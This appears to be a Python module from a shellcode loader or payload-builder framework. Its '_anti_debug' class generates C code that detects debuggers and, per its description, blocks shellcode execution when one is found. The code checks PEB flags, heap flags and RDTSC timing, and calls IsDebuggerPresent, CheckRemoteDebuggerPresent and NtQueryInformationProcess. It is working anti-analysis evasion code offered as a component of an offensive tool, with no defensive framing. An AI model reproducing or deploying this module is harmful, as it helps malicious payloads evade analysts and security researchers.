class _anti_debug:
    def __init__(self):
        self.name = "anti-debug"
        self.desc = "Anti-Debug: detects debuggers and blocks shellcode execution"

    def gen_header(self):
        return "int _check_debug(void);"

    def gen_helpers(self):
        return """
static int _check_peb_flag(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    unsigned char being_debugged = *(unsigned char*)((unsigned char*)peb + 2);
    if (being_debugged) return 1;

    unsigned long nt_global_flag = *(unsigned long*)((unsigned char*)peb + 0x68);
    if (nt_global_flag & 0x70) return 1;

    return 0;
}

static int _check_heap_flags(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;

    void* heap = *(void**)((unsigned char*)peb + 0x30);
    if (!heap) return 0;

    unsigned long flags = *(unsigned long*)((unsigned char*)heap + 0x14);
    unsigned long force_flags = *(unsigned long*)((unsigned char*)heap + 0x18);

    if ((flags & 0x40000000) || (force_flags & 0x40000000)) return 1;

    return 0;
}

static unsigned long long _rdtsc_diff(void) {
    unsigned long long t1 = __rdtsc();
    for (volatile int i = 0; i < 100; i++);
    unsigned long long t2 = __rdtsc();
    return t2 - t1;
}

static int _check_timing(void) {
    unsigned long long diff1 = _rdtsc_diff();
    unsigned long long diff2 = _rdtsc_diff();

    if (diff1 > 1000 || diff2 > 1000) return 1;

    return 0;
}
"""

    def gen_code(self):
        return """
int _check_debug(void) {
    if (_check_peb_flag()) return 1;
    if (_check_heap_flags()) return 1;
    if (_check_timing()) return 1;

    typedef int (WINAPI *fn_is_debugger_present)(void);
    fn_is_debugger_present is_present = (fn_is_debugger_present)GetProcAddress(GetModuleHandleA("kernel32.dll"), "IsDebuggerPresent");
    if (is_present && is_present()) return 1;

    typedef int (WINAPI *fn_check_remote)(void*, void*);
    fn_check_remote check_remote = (fn_check_remote)GetProcAddress(GetModuleHandleA("kernel32.dll"), "CheckRemoteDebuggerPresent");
    if (check_remote) {
        int result = 0;
        check_remote((void*)-1, &result);
        if (result) return 1;
    }

    typedef int (NTAPI *fn_query_info)(void*, int, void*, unsigned long, unsigned long*);
    fn_query_info query_info = (fn_query_info)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueryInformationProcess");
    if (query_info) {
        void* debug_port = 0;
        unsigned long ret_len = 0;
        int status = query_info((void*)-1, 7, &debug_port, sizeof(debug_port), &ret_len);
        if (status >= 0 && debug_port) return 1;
    }

    return 0;
}
"""
